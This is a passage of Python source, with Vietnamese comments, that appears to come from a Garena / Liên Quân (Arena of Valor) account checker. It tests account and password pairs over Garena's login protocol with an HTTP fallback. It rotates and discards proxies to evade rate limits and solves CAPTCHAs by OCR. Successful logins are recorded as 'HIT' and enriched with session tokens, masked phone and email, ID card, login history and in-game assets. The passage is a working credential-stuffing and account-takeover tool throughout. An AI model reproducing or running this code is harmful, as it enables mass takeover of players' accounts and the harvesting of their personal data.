        return True
    if re.search(r"\b(I{1,3}|IV|V)\b", s) and re.search(r"[A-Za-zÀ-ỹ]", s):
        return True
    if re.search(r"\d+\s*sao", s, re.I):
        return True
    return False


def _deep_pick_rank_name(obj, depth: int = 0) -> str:
    """Lấy tên rank từ nhiều shape JSON."""
    if depth > 4 or not obj:
        return ""
    name_keys = (
        "rankName", "rank_name", "tierName", "tier_name", "name",
        "rank", "tier", "gradeName", "title", "rankTitle", "showName",
    )
    if isinstance(obj, dict):
        for k in name_keys:
            v = obj.get(k)
            if isinstance(v, str) and v.strip() and not v.strip().isdigit():
                # tránh nhầm nickname player
                if k == "name" and not _looks_like_rank_label(v):
                    continue
                s = v.strip()
                if _looks_like_rank_label(s) or k in (
                    "rankName", "rank_name", "tierName", "tier_name", "rankTitle", "gradeName"
                ):
                    return s
        for nk in ("rank", "rankInfo", "rank_info", "tier", "grade", "ladder"):
            nested = obj.get(nk)
            if isinstance(nested, dict):
                n = _deep_pick_rank_name(nested, depth + 1)
                if n:
                    return n
            elif isinstance(nested, str) and nested.strip() and not nested.strip().isdigit():
                if _looks_like_rank_label(nested) or nk == "rank":
                    return nested.strip()
    return ""


def _fetch_kientuong_player(sock, session_key: bytes, proxy=None) -> dict:
    """kientuong.lienquan.garena.vn: level, registerTime, banInfo, rank/stars."""
    if not HAS_REQUESTS:
        return {}
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, "https://kientuong.lienquan.garena.vn/auth/login/callback") +
            _pf_varint(3, 1) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        redir_raw = _proto_get(fields, 2, b'')
        redirect = redir_raw.decode('utf-8') if isinstance(redir_raw, bytes) else (str(redir_raw) if redir_raw else '')
        if not redirect:
            return {}
        sess = _get_http_session(proxy)
        # Follow redirects để cookie session kientuong được set đầy đủ
        try:
            sess.get(
                redirect,
                allow_redirects=True,
                verify=False,
                timeout=10,
                headers={"User-Agent": _random_android_browser_ua()},
            )
        except Exception:
            try:
                sess.get(redirect, allow_redirects=False, verify=False, timeout=8)
            except Exception:
                return {}
        if not sess.cookies:
            return {}

        player = {}
        player_status = ""
        raw_kt = {}
        # Thử vài path player API (site đôi khi đổi)
        for path in (
            "https://kientuong.lienquan.garena.vn/api/player/get",
            "https://kientuong.lienquan.garena.vn/api/player/info",
            "https://kientuong.lienquan.garena.vn/api/user/get",
        ):
            try:
                resp2 = sess.get(path, verify=False, timeout=8)
                if resp2.status_code != 200:
                    continue
                try:
                    raw_kt = resp2.json() or {}
                except Exception:
                    continue
                if not isinstance(raw_kt, dict):
                    continue
                player = (
                    raw_kt.get("player")
                    or raw_kt.get("data")
                    or raw_kt.get("user")
                    or {}
                )
                if isinstance(player, dict) and player:
                    player_status = (
                        raw_kt.get("playerStatus")
                        or raw_kt.get("status")
                        or ""
                    )
                    break
            except Exception:
                continue
        if not isinstance(player, dict) or not player:
            return {}

        import datetime
        reg_ts = player.get("registerTime") or player.get("register_time") or player.get("createTime")
        try:
            reg_ts = int(reg_ts or 0)
        except Exception:
            reg_ts = 0
        if reg_ts > 10_000_000_000:
            reg_ts //= 1000
        reg_str = _safe_fromtimestamp(reg_ts, "%H:%M:%S %d-%m-%Y") if reg_ts > 0 else ""

        # Rank name + stars (nhiều shape)
        rank_str = _deep_pick_rank_name(player)
        rank_stars_kt = _deep_pick_rank_stars(player)
        if not rank_stars_kt and rank_str:
            rank_stars_kt = _extract_rank_stars(rank_str, 0)

        ban_payload = [
            player.get("banInfo"),
            player.get("punishInfo"),
            player.get("punishment"),
            {
                "isBan": player.get("isBan"),
                "isBanned": player.get("isBanned"),
                "banned": player.get("banned"),
                "ban": player.get("ban"),
                "banStatus": player.get("banStatus"),
                "status": player.get("status"),
                "state": player.get("state"),
                "endTime": player.get("endTime"),
                "banEndTime": player.get("banEndTime"),
                "unbanTime": player.get("unbanTime"),
                "expireAt": player.get("expireAt"),
                "expiredAt": player.get("expiredAt"),
                "banTime": player.get("banTime"),
            },
        ]
        try:
            level = int(player.get("level") or player.get("roleLevel") or 0)
        except Exception:
            level = 0
        out = {
            "level": level,
            "register_time": reg_str,
            "banned": "YES" if _is_banned_info(ban_payload) else "NO",
            "rank": rank_str,
            "rank_stars": rank_stars_kt,
            "_raw_player": player,
            "_source": "kientuong",
        }
        if player_status:
            out["player_status"] = str(player_status)
        # name LQ nếu có
        for nk in ("name", "roleName", "nickname", "nickName"):
            if player.get(nk) and isinstance(player.get(nk), str):
                out["name"] = player.get(nk).strip()
                break
        return out
    except Exception:
        pass
    return {}


# ── Core check ────────────────────────────────────────────────────────────────
_PROXY_ERRORS = (
    'Proxy closed connection',
    'Proxy CONNECT failed',
    'Proxy CONNECT response too large',
    'ProxyError',
    'Cannot connect to proxy',
    'Failed to establish a new connection',
    'SOCKS5',
    'socks5',
    'proxy rejected connection',
    'Tunnel connection failed',
    '407 Proxy Authentication Required',
    '403 Forbidden',
    'No connection could be made',
    'Connection dropped',
    'target machine actively refused',
    'A connection attempt failed',
    'connected party did not properly respond',
    'getaddrinfo failed',
    'Connection refused',
)

def _is_proxy_error(detail: str) -> bool:
    if not detail:
        return False
    return any(err in detail for err in _PROXY_ERRORS)


def _is_port_exhaustion(detail: str) -> bool:
    if not detail:
        return False
    return '10048' in detail or 'Only one usage' in detail


def _hit_info_score(h: dict) -> int:
    """Điểm đầy đủ info — dùng chọn best_hit khi recheck proxy."""
    if not isinstance(h, dict) or h.get("status") != "HIT":
        return -1
    s = 0
    if h.get("_acct_sec_ok"):
        s += 20
    if h.get("_tcp_acct_ok"):
        s += 3
    if _truthy_mask(h.get("masked_phone")) or _truthy_mask(h.get("aov_prefill_mobile")):
        s += 8
    if _truthy_mask(h.get("masked_email")):
        s += 8
    if int(h.get("email_v") or 0) > 0 or h.get("email_verified"):
        s += 3
    if h.get("password_set"):
        s += 4
    if h.get("fb_linked") or h.get("fb_uid"):
        s += 4
    if _truthy_mask(h.get("idcard")):
        s += 3
    if h.get("authenticator_enable") or h.get("two_step_verify"):
        s += 2
    sk = h.get("aov_skins") or {}
    if isinstance(sk, dict):
        if sk.get("_skins_ok") or sk.get("total_skins") is not None:
            s += 6
        try:
            s += min(int(sk.get("total_skins") or 0), 20)
        except Exception:
            pass
    if h.get("aov_name") or h.get("aov_rank"):
        s += 4
    try:
        s += min(int(h.get("aov_rank_stars") or 0), 15)
    except Exception:
        pass
    if h.get("aov_level"):
        s += 2
    if h.get("shells"):
        s += 1
    if h.get("login_history"):
        s += 2
    if not h.get("_info_fetch_incomplete"):
        s += 5
    return s


def _merge_hit_prefer(base: dict, newer: dict) -> dict:
    """
    Gộp 2 HIT: giữ field tốt nhất từ mỗi lần check (tránh mất SĐT/email/skin
    khi recheck proxy lần sau fail partial).
    """
    if not isinstance(base, dict):
        return dict(newer or {})
    if not isinstance(newer, dict):
        return dict(base)
    out = dict(base)
    # scalar prefer non-empty / higher
    prefer_keys = (
        "masked_phone", "masked_email", "idcard", "aov_prefill_mobile",
        "aov_name", "aov_rank", "aov_server", "nickname", "username",
        "sso_key", "session_token", "aov_access_token", "init_ip",
        "last_login", "last_login_best", "garena_created", "fb_uid",
        "fb_account_name", "country", "acc_country", "country_code", "region",
        "aov_reg_time", "last_session_ip", "last_session_country",
    )
    for k in prefer_keys:
        nv, ov = newer.get(k), out.get(k)
        if nv in (None, "", [], {}):
            continue
        if ov in (None, "", [], {}):
            out[k] = nv
        elif k in ("masked_phone", "masked_email", "aov_prefill_mobile", "idcard"):
            if _truthy_mask(nv) and (not _truthy_mask(ov) or len(str(nv)) > len(str(ov))):
                out[k] = nv
        elif k == "aov_rank":
            # giữ rank text dài hơn / có sao
            if len(str(nv)) > len(str(ov)):
                out[k] = nv
        else:
            if not ov:
                out[k] = nv

    # bool / flags: OR
    for k in ("password_set", "email_verified", "mobile_bound", "fb_linked",
              "account_secured", "_acct_sec_ok", "_tcp_acct_ok"):
        if newer.get(k) or out.get(k):
            out[k] = bool(newer.get(k) or out.get(k))

    # ints: max (không để 0 đè số thật)
    for k in ("email_v", "shells", "aov_level", "aov_rank_stars",
              "authenticator_enable", "two_step_verify", "suspicious"):
        try:
            ov = int(out.get(k) or 0)
            nv = int(newer.get(k) or 0)
            if nv > ov:
                out[k] = nv
                if k == "aov_rank_stars" and newer.get("aov_rank_source"):
                    out["aov_rank_source"] = newer.get("aov_rank_source")
            elif k not in out and newer.get(k) is not None:
                out[k] = nv
        except Exception:
            if newer.get(k) not in (None, "") and not out.get(k):
                out[k] = newer.get(k)

    # rank name: giữ base rõ; ưu tiên bản có stars cao hơn
    try:
        os_ = int(out.get("aov_rank_stars") or 0)
        ns_ = int(newer.get("aov_rank_stars") or 0)
    except Exception:
        os_, ns_ = 0, 0
    if newer.get("aov_rank") and (ns_ > os_ or not out.get("aov_rank")):
        out["aov_rank"] = _rank_base_name(newer.get("aov_rank")) or newer.get("aov_rank")
        if ns_ > 0:
            out["aov_rank_stars"] = ns_
        if newer.get("aov_rank_source"):
            out["aov_rank_source"] = newer.get("aov_rank_source")
    if newer.get("aov_rank_id") is not None and (ns_ >= os_ or out.get("aov_rank_id") is None):
        out["aov_rank_id"] = newer.get("aov_rank_id")

    # skins: prefer higher total_skins / _skins_ok — never let empty partial wipe
    sk_n = newer.get("aov_skins") if isinstance(newer.get("aov_skins"), dict) else {}
    sk_o = out.get("aov_skins") if isinstance(out.get("aov_skins"), dict) else {}
    if sk_n or sk_o:
        out["aov_skins"] = _merge_skins_prefer(sk_o, sk_n)

    for k in ("login_history", "sensitive_ops", "recent_games", "recent_game_names"):
        nv = newer.get(k)
        ov = out.get(k)
        if nv and (not ov or (isinstance(nv, list) and isinstance(ov, list) and len(nv) > len(ov))):
            out[k] = nv

    # extra discovered keys: union
    for k in ("_extra_discovered", "_api_dump_paths"):
        nv, ov = newer.get(k), out.get(k)
        if isinstance(nv, dict) and isinstance(ov, dict):
            merged = dict(ov)
            merged.update(nv)
            out[k] = merged
        elif nv and not ov:
            out[k] = nv

    # incomplete flags: chỉ incomplete nếu CẢ HAI thiếu (và không có _acct_sec_ok)
    if out.get("_acct_sec_ok") or newer.get("_acct_sec_ok"):
        out["_acct_sec_ok"] = True
        out["_info_fetch_incomplete"] = False
        out["_needs_proxy_recheck"] = False
        out["_fetch_incomplete"] = False
    else:
        out["_info_fetch_incomplete"] = bool(
            out.get("_info_fetch_incomplete") and newer.get("_info_fetch_incomplete", True)
        )
        out["_fetch_incomplete"] = bool(out.get("_info_fetch_incomplete"))

    # status HIT sticky — never demote HIT → ERROR on partial recheck
    if out.get("status") == "HIT" or newer.get("status") == "HIT":
        out["status"] = "HIT"
    out["account"] = newer.get("account") or out.get("account")
    out["password"] = newer.get("password") or out.get("password")
    if newer.get("uid") and not out.get("uid"):
        out["uid"] = newer.get("uid")
    return out


def check_login(account: str, password: str, timeout: int = 7, fetch_info: bool = False, proxy=None, debug: bool = False, acc_idx: int = -1) -> dict:
    result = None
    best_hit = None  # giữ HIT tốt nhất nếu recheck info nhiều lần
    proxy_fails = 0
    info_rechecks = 0
    no_proxy_mode = (proxy is None and not _proxy_list)
    if no_proxy_mode and not debug:
        timeout = min(timeout, _DIRECT_LOGIN_TIMEOUT)
    if _proxy_list:
        # Retry đủ dài: die proxy / fetch thiếu → loại proxy + xoay mới
        max_retries = max(6, min(max(len(_proxy_list), 6), 12))
    elif proxy is not None:
        max_retries = 3
    else:
        max_retries = max(_DIRECT_LOGIN_RETRIES, 2) if no_proxy_mode else 5

    def _drop_proxy(p, reason: str = ""):
        """Loại proxy hỏng khỏi pool (die/error/fetch thiếu)."""
        if p and _proxy_list:
            _mark_proxy_bad(p, reason or "proxy_bad")

    for _retry in range(max_retries):
        if _proxy_list:
            # Prefer assigned live proxy; fall back to deck rotation on later retries
            if _retry == 0:
                proxy = _pick_live_proxy(acc_idx if acc_idx >= 0 else 0, max_scan=12)
            else:
                proxy = (
                    _proxy_fallback_for_account(acc_idx if acc_idx >= 0 else 0, _retry)
                    or _pick_live_proxy(acc_idx if acc_idx >= 0 else _retry, max_scan=15)
                    or _next_proxy()
                )
            if proxy is None:
                result = {
                    "account": account, "password": password,
                    "status": "PROXY_FAIL",
                    "detail": "Khong co proxy nao con song trong list",
                }
                if best_hit:
                    return best_hit
                return result
        elif proxy is None:
            proxy = _next_proxy() if _proxy_list else None

        result = _check_login_once(account, password, timeout, fetch_info, proxy, debug=debug, acc_idx=acc_idx)
        detail = result.get('detail', '') or ''
        status = result.get('status', '') or ''

        if status == 'HIT':
            # merge vào best_hit (không mất field tốt từ lần trước)
            if best_hit is None:
                best_hit = dict(result)
            else:
                best_hit = _merge_hit_prefer(best_hit, result)
                if not _needs_info_recheck(best_hit) and _hit_info_score(best_hit) >= _hit_info_score(result):
                    result = best_hit

            # Fetch thiếu / block → LOẠI proxy + retry proxy mới
            if fetch_info and _needs_info_recheck(result) and _proxy_list and _retry < max_retries - 1:
                info_rechecks += 1
                _drop_proxy(proxy, 'info_fetch_incomplete_or_blocked')
                if debug:
                    result.setdefault('debug', {})['info_recheck'] = info_rechecks
                    result.setdefault('debug', {})['info_score'] = _hit_info_score(result)
                    result.setdefault('debug', {})['dropped_proxy'] = str(_proxy_key(proxy) if proxy else '')
                time.sleep(0.35 * min(info_rechecks, 3))
                continue
            # HIT đủ info (hoặc hết proxy/retry)
            if not _needs_info_recheck(result):
                _mark_proxy_good(proxy)
            if best_hit and _hit_info_score(best_hit) > _hit_info_score(result):
                return best_hit
            # còn incomplete nhưng hết retry → trả best_hit đã merge
            if best_hit:
                return _merge_hit_prefer(best_hit, result)
            return result

        # CAPTCHA / rate-limit: loại proxy, xoay
        if 'result=3' in detail or status == 'CAPTCHA':
            _drop_proxy(proxy, detail or status)
            if _proxy_list and _retry < max_retries - 1:
                proxy_fails += 1
                time.sleep(0.25 * (_retry + 1))
                continue
            return best_hit or result

        # 101/105/174 = acc identity — không phải lỗi proxy
        if any(c in detail for c in ('result=101', 'result=105', 'result=174')):
            return result

        if _is_port_exhaustion(detail):
            _drop_proxy(proxy, detail)
            proxy_fails += 1
            time.sleep(0.3)
            continue

        if status == 'TIMEOUT' and no_proxy_mode:
            result['status'] = 'PORT_BLOCKED'
            result['detail'] = 'Port 19000 bi chan (ISP/Garena ban IP). Dung proxy de bypass.'
            return best_hit or result

        # ERROR / TIMEOUT / proxy lỗi → loại proxy, xoay proxy mới
        if status in ('ERROR', 'TIMEOUT', 'PROXY_FAIL') or _is_proxy_error(detail):
            proxy_fails += 1
            _drop_proxy(proxy, detail or status)
            if _proxy_list and _retry < max_retries - 1:
                time.sleep(0.25 * min(proxy_fails, 3))
                continue
            return best_hit or result

        if detail == 'Empty LoginReply data':
            _drop_proxy(proxy, detail)
            if _proxy_list and _retry < max_retries - 1:
                proxy_fails += 1
                continue
            return best_hit or result

        # INVALID / NOT_FOUND / BANNED / MISS thật → giữ proxy (không phải proxy die)
        if status in ('INVALID', 'NOT_FOUND', 'BANNED', 'SEC_BANNED', 'MISS'):
            _mark_proxy_good(proxy)
        return result

    if best_hit:
        if result and result.get('status') == 'HIT':
            return _merge_hit_prefer(best_hit, result)
        return best_hit

    if result:
        if no_proxy_mode and result.get('status') == 'TIMEOUT':
            result['status'] = 'PORT_BLOCKED'
            result['detail'] = 'Port 19000 bi chan (ISP/Garena ban IP). Dung proxy de bypass.'
        elif proxy_fails >= 3 and result.get('status') != 'HIT':
            result['status'] = 'PROXY_FAIL'
            result['detail'] = f'proxy_error x{proxy_fails}'
    return result


def _check_login_once(account: str, password: str, timeout: int = 7, fetch_info: bool = False, proxy=None, debug: bool = False, acc_idx: int = -1) -> dict:
    global _HOST_IP
    _begin_check_context(account, password, acc_idx)
    # Acquire connection slot — giai phong tu dong khi ham ket thuc
    _conn_sem.acquire()
    sock = None
    dbg = {}
    try:
        host_ip = _resolve_host_ip()
        if proxy:
            sock, host_ip = _connect_garena_via_proxy(proxy, timeout)
            if debug:
                dbg["connect_via"] = host_ip
        else:
            # Retry toi da 3 lan neu bi WinError 10048 (Windows het ephemeral port)
            direct_attempts = _DIRECT_CONNECT_ATTEMPTS if not _proxy_list else 3
            for _attempt in range(direct_attempts):
                try:
                    sock = _make_fast_socket(timeout)
                    sock.connect((host_ip, PORT))
                    break  # ket noi thanh cong
                except OSError as _e:
                    try: sock.close()
                    except Exception: pass
                    sock = None
                    if getattr(_e, 'winerror', None) == 10048 and _attempt < direct_attempts - 1:
                        time.sleep(0.5 * (_attempt + 1))
                        continue
                    raise

        # Step 1: CMD_LOGIN_PREPARE (256)
        rand_key  = os.urandom(16)
        prep_body = _build_login_prepare(account, rand_key)
        sock.sendall(_build_frame(CMD_LOGIN_PREPARE, prep_body))

        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN_PREPARE, max_tries=5)
        result_code = hdr.get(5, 0)
        if debug:
            dbg.update({
                "prepare_result": result_code,
                "prepare_body_len": len(body) if body else 0,
            })
        if result_code != 0:
            # Ánh xạ mã lỗi từ GxxData.Constant.Result (login/d.java AnonymousClass8)
            # 1=ERROR_AUTH(sai pass), 2=ACCOUNT_NOT_EXIST, 3=ERROR_CAPTCHA(rate-limit),
            # 4=ERROR_AUTH_USER_BAN, 5=ERROR_AUTH_SECURITY_BAN
            
            if result_code == 3:
                # Thu giai CAPTCHA tu dong bang ddddocr truoc khi fallback HTTP
                # Cho phep thu giai toi da 3 lan voi anh moi moi lan
                for attempt_solve in range(3):
                    ckey, ctext = _solve_garena_captcha(proxy_dict=_get_http_proxies(proxy))
                    if ckey and ctext:
                        # Garena CAPTCHA thuong 5-6 ky tu. Neu ddddocr tra ve qua ngan (<5), bo qua lay anh khac.
                        if len(ctext) < 5:
                            if debug:
                                dbg[f"tcp_captcha_attempt_{attempt_solve}_short"] = ctext
                            continue
                            
                        if debug: dbg[f"tcp_captcha_solve_attempt_{attempt_solve}"] = ctext
                        
                        # Gui lai LOGIN_PREPARE voi captcha
                        prep_body = _build_login_prepare(account, rand_key, captcha_key=ckey, captcha=ctext)
                        sock.sendall(_build_frame(CMD_LOGIN_PREPARE, prep_body))
                        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN_PREPARE, max_tries=5)
                        result_code = hdr.get(5, 0)
                        
                        if debug: dbg[f"tcp_captcha_solve_result_{attempt_solve}"] = result_code
                        
                        if result_code == 0:
                            break # Thanh cong!
                        elif result_code != 3:
                            break # Loi khac (sai pass, ban, v.v.) -> thoat de xu ly ben duoi
                    else:
                        break # Khong lay duoc anh hoac loi OCR -> thoat
                
                # Neu thanh cong (result=0), tiep tuc luong binh thuong vao Step 2
                # Neu van failure (!=0), se thuc hien fallback HTTP ben duoi

            if result_code != 0:
                http_r = {}
                # CAPTCHA (3) hoặc GXX identity reject (101/105/174) → thử HTTP SSO
                # (chưa check pass trên TCP; SSO có thể vẫn login được)
                if result_code in _PREPARE_HTTP_FALLBACK_CODES and HAS_REQUESTS:
                    if debug:
                        dbg["prepare_http_fallback"] = result_code
                    http_r = _http_login_garena(account, password, proxy=proxy, timeout=timeout)
                    # HIT khi có access_token (AoV) HOẶC session_key (Account Center)
                    if http_r.get('access_token') or http_r.get('session_key'):
                        out = {
                            "account": account, "password": password,
                            "status": "HIT", "_login_method": "http",
                            "aov_token": http_r.get("access_token") or "",
                        }
                        if http_r.get("session_key"):
                            out["_http_session_key"] = http_r["session_key"]
                        if http_r.get("uid") and not out.get("uid"):
                            out["uid"] = http_r.get("uid")
                        if fetch_info:
                            out = _enrich_http_hit(out, http_r, proxy=proxy)
                        if debug:
                            dbg["http_fallback_ok"] = True
                            out["debug"] = dbg
                        return out
                    err_code = str(http_r.get('error_code', '') or '')
                    err_msg = str(http_r.get('error', '') or '')
                    if err_code in ('invalid_grant', 'access_denied', 'error_auth') or 'password' in err_msg.lower():
                        out = {"account": account, "password": password,
                               "status": "INVALID",
                               "detail": f"TCP_PREPARE={result_code} HTTP_SAI_PASS ({err_code or err_msg})"}
                    elif err_code in ('account_not_exist', 'error_account_not_exist') or result_code in _PREPARE_SKIP_CODES:
                        # TCP 105 + HTTP cũng không có acc → username không tồn tại / không phải Garena
                        out = {
                            "account": account, "password": password,
                            "status": "NOT_FOUND" if result_code in (2,) or err_code == 'account_not_exist' else "MISS",
                            "detail": (
                                f"PREPARE result={result_code}: GXX từ chối username "
                                f"(chưa check mật khẩu). HTTP: {err_code or err_msg or 'fail'}. "
                                f"Thường là acc không tồn tại / đã xóa / không phải Garena GXX."
                            ),
                        }
                    elif result_code == 3:
                        out = {"account": account, "password": password,
                               "status": "CAPTCHA",
                               "detail": f"TCP_CAPTCHA HTTP_ERR={err_msg or err_code}"}
                    else:
                        out = {"account": account, "password": password,
                               "status": "MISS",
                               "detail": f"PREPARE result={result_code} HTTP_ERR={err_msg or err_code}"}
                    if debug:
                        dbg["http_fallback_err"] = http_r
                        out["debug"] = dbg
                    return out

                # Các lỗi khác (sai pass, ban, không tìm thấy, …) — không fallback HTTP
                status_map = {
                    1: ("INVALID",    f"WRONG_PASSWORD result={result_code}"),
                    2: ("NOT_FOUND",  f"ACCOUNT_NOT_EXIST result={result_code}"),
                    3: ("CAPTCHA",    f"PREPARE_CAPTCHA result={result_code}"),
                    4: ("BANNED",     f"USER_BANNED result={result_code}"),
                    5: ("SEC_BANNED", f"SECURITY_BANNED result={result_code}"),
                    101: ("MISS", "PREPARE result=101: username không hợp lệ trên GXX (chưa check pass)"),
                    105: ("MISS", "PREPARE result=105: GXX không nhận username (acc không tồn tại/đã xóa/không phải Garena — chưa check pass)"),
                    174: ("MISS", "PREPARE result=174: GXX từ chối identity (chưa check pass)"),
                }
                status, detail = status_map.get(
                    result_code,
                    ("MISS", f"PREPARE_FAIL result={result_code}"),
                )
                out = {"account": account, "password": password, "status": status, "detail": detail}
                if debug:
                    out["debug"] = dbg
                return out

            # result_code == 0: CAPTCHA da giai thanh cong hoac khong bi CAPTCHA → tiep tuc Step 2

        prep_reply = _proto_decode(body)
        reply_key  = _proto_get(prep_reply, 1, b'')
        reply_data = _proto_get(prep_reply, 2, b'')
        if debug:
            dbg.update({
                "prepare_has_key": bool(reply_key),
                "prepare_has_data": bool(reply_data),
                "prepare_key_len": len(reply_key) if isinstance(reply_key, (bytes, bytearray)) else 0,
                "prepare_data_len": len(reply_data) if isinstance(reply_data, (bytes, bytearray)) else 0,
            })
        if not reply_key or not reply_data:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "Empty LoginPrepareReply"}
            if debug:
                out["debug"] = dbg
            return out

        prep_data   = _proto_decode(xtea_decrypt(reply_data, reply_key))
        salt        = _proto_get(prep_data, 1, b'')
        verify_code = _proto_get(prep_data, 2, b'')
        salt        = salt.decode('utf-8')        if isinstance(salt,        bytes) else salt
        verify_code = verify_code.decode('utf-8') if isinstance(verify_code, bytes) else verify_code
        if debug:
            dbg.update({
                "salt_len": len(salt) if isinstance(salt, str) else 0,
                "verify_len": len(verify_code) if isinstance(verify_code, str) else 0,
            })

        # Step 2: CMD_LOGIN (257)
        login_body, xtea_key = _build_login(account, password, salt, verify_code)
        sock.sendall(_build_frame(CMD_LOGIN, login_body))

        hdr, body = _recv_cmd_frame(sock, CMD_LOGIN, max_tries=5)
        result_code = hdr.get(5, 0)
        if debug:
            dbg.update({
                "login_result": result_code,
                "login_body_len": len(body) if body else 0,
            })
        if result_code != 0:
            out = {"account": account, "password": password,
                   "status": "INVALID", "detail": f"LOGIN_FAIL result={result_code}"}
            if debug:
                out["debug"] = dbg
            return out

        login_reply = _proto_decode(body)
        enc_reply   = _proto_get(login_reply, 1, b'')
        if debug:
            dbg.update({
                "login_has_enc": bool(enc_reply),
                "login_enc_len": len(enc_reply) if isinstance(enc_reply, (bytes, bytearray)) else 0,
            })
        if not enc_reply:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "Empty LoginReply data"}
            if debug:
                out["debug"] = dbg
            return out

        reply_decoded = _proto_decode(xtea_decrypt(enc_reply, xtea_key))
        uid           = _proto_get(reply_decoded, 1, 0)
        session_key   = _proto_get(reply_decoded, 2, b'')
        if debug:
            dbg.update({
                "uid": uid,
                "session_key_len": len(session_key) if isinstance(session_key, (bytes, bytearray)) else 0,
            })

        if not uid:
            out = {"account": account, "password": password,
                   "status": "ERROR", "detail": "UID=0 in reply"}
            if debug:
                out["debug"] = dbg
            return out

        result = {
            "account": account, "password": password, "status": "HIT",
            "uid": uid,
            "session_key": session_key.hex() if isinstance(session_key, bytes) else "",
        }
        if debug:
            result["debug"] = dbg

        # ── Post-login: fetch extra info ──
        # Login đã OK → mọi lỗi fetch info chỉ làm partial HIT, không đổi status ERROR
        if fetch_info and isinstance(session_key, bytes) and len(session_key) == 16:
          try:
            try:
                sock.settimeout(_INFO_FETCH_TIMEOUT)
            except Exception:
                pass

            # ── Phase 1: TCP commands (sequential, same socket) ──
            # CRITICAL ORDER: sso_key / session_token FIRST.
            # CMD 342 (account info) often never replies and used to burn the
            # socket timeout → sso_key empty → Email/SĐT always "No".
            try:
                sock.settimeout(_INFO_FETCH_TIMEOUT)
            except Exception:
                pass

            # INFO_FETCH_ORDER: sso/session tokens FIRST (tránh CMD 342 block → mất Email/SĐT)
            result['_info_fetch_order'] = list(INFO_FETCH_ORDER)
            sso = _fetch_sso_key_with_retry(sock, session_key)
            sso_key = (sso.get('sso_key', '') or '').strip()
            if sso_key:
                result['sso_key'] = sso_key
            try:
                if sso:
                    extra_dump_and_search("tcp_sso_key", sso, meta={"acc": account})
            except Exception:
                pass

            sess_tok = _fetch_session_token(sock, session_key)
            session_token = (sess_tok.get('session_token', '') or '').strip()
            if session_token:
                result['session_token'] = session_token

            _pool = _ensure_http_pool()
            _futs = {}
            # Account security ASAP — uses sso_key (and 278 token) as session_key
            alt_keys = [session_token] if session_token else []
            acct_sec = _fetch_account_security(
                sso_key, proxy, account=account, password=password, alt_keys=alt_keys,
            )
            _apply_acct_sec(result, acct_sec)
            result['_acct_sec_ok'] = bool(acct_sec)
            try:
                if acct_sec:
                    disc = extra_dump_and_search(
                        "account_security",
                        acct_sec,
                        known_fields={
                            "masked_phone", "masked_email", "idcard", "email_v",
                            "authenticator_enable", "two_step_verify", "password_set",
                            "login_history", "country", "country_code", "shell",
                        },
                        meta={"acc": account},
                    )
                    if disc.get("extra_keys"):
                        result.setdefault("_extra_discovered", {}).update(disc["extra_keys"])
                        apply_extra_discovered_fields(result, disc["extra_keys"])
            except Exception:
                pass
            if sso_key:
                _futs['uac'] = _pool.submit(_fetch_uac_country, sso_key, proxy)
                # napthe: server LQ + verified + shell/2FA detail (hidden so với init)
                _futs['napthe'] = _pool.submit(_fetch_napthe_bundle, sso_key, proxy)
            if session_token:
                _futs['recent_games'] = _pool.submit(_fetch_recent_games, session_token, proxy)

            # Remaining TCP info (best-effort) — NON-DESTRUCTIVE (không đè 0/'' lên field tốt)
            login_info = _fetch_login_info(sock, session_key) or {}
            try:
                if login_info:
                    extra_dump_and_search("tcp_login_info", login_info, meta={"acc": account})
            except Exception:
                pass
            if login_info.get('region'):
                result['region'] = _prefer_str_field(result.get('region'), login_info.get('region'))
            if login_info.get('shells') is not None:
                result['shells'] = _prefer_max_int(result.get('shells'), login_info.get('shells'))
            if login_info.get('topup_time'):
                result['topup_time'] = login_info.get('topup_time') or result.get('topup_time')
            ll = login_info.get('last_login', 0)
            if ll:
                s = _safe_fromtimestamp(ll, '%Y-%m-%d %H:%M:%S')
                if s:
                    result['last_login'] = s
            ct = login_info.get('created_time', 0)
            if ct:
                s = _safe_fromtimestamp(ct, '%H:%M:%S %d-%m-%Y')
                if s:
                    result['garena_created'] = s
            if login_info.get('fb_uid_login'):
                result['fb_uid'] = login_info['fb_uid_login']
                result['fb_linked'] = True
            if login_info.get('fb_link_time'):
                s = _safe_fromtimestamp(login_info['fb_link_time'], '%d-%m-%Y')
                if s:
                    result['fb_link_time'] = s
            if login_info.get('last_session_ip'):
                result['last_session_ip'] = login_info['last_session_ip']
            if login_info.get('last_session_country'):
                result['last_session_country'] = login_info['last_session_country']
            if login_info.get('last_session_time'):
                s = _safe_fromtimestamp(login_info['last_session_time'], '%d-%m-%Y %H:%M')
                if s:
                    result['last_session_time'] = s

            basic = _fetch_user_basic(sock, uid, session_key) or {}
            if basic.get('username'):
                result['username'] = _prefer_str_field(result.get('username'), basic.get('username'))
            if basic.get('nickname'):
                result['nickname'] = _prefer_str_field(result.get('nickname'), basic.get('nickname'))

            # CMD 342: merge OR — không hạ True → False nếu init đã có
            acct = _fetch_account_info_with_retry(sock, session_key)
            if acct:
                if acct.get('password_set'):
                    result['password_set'] = True
                if acct.get('email_verified'):
                    result['email_verified'] = True
                if acct.get('mobile_bound'):
                    result['mobile_bound'] = True
                if acct.get('account_secured'):
                    result['account_secured'] = True
            # Infer TCP-style flags from account/init when CMD 342 missing/partial
            if result.get('_acct_sec_ok') or _truthy_mask(result.get('masked_phone')):
                if _truthy_mask(result.get('masked_phone')):
                    result['mobile_bound'] = True
                if int(result.get('email_v') or 0) > 0 or _truthy_mask(result.get('masked_email')):
                    if int(result.get('email_v') or 0) > 0:
                        result['email_verified'] = True
            result['_tcp_acct_ok'] = bool(acct)

            fb = _fetch_fb_info(sock, session_key)
            if fb.get('fb_linked'):
                result['fb_linked'] = True
            uid = _normalize_fb_uid(fb.get('fb_uid'))
            if uid:
                result['fb_uid'] = uid
                result['fb_linked'] = True
            # Gộp FB uid từ login_info / account init / CMD 467
            _finalize_fb_fields(result)

            # AoV OAuth token (for weekly/aov_info HTTP APIs)
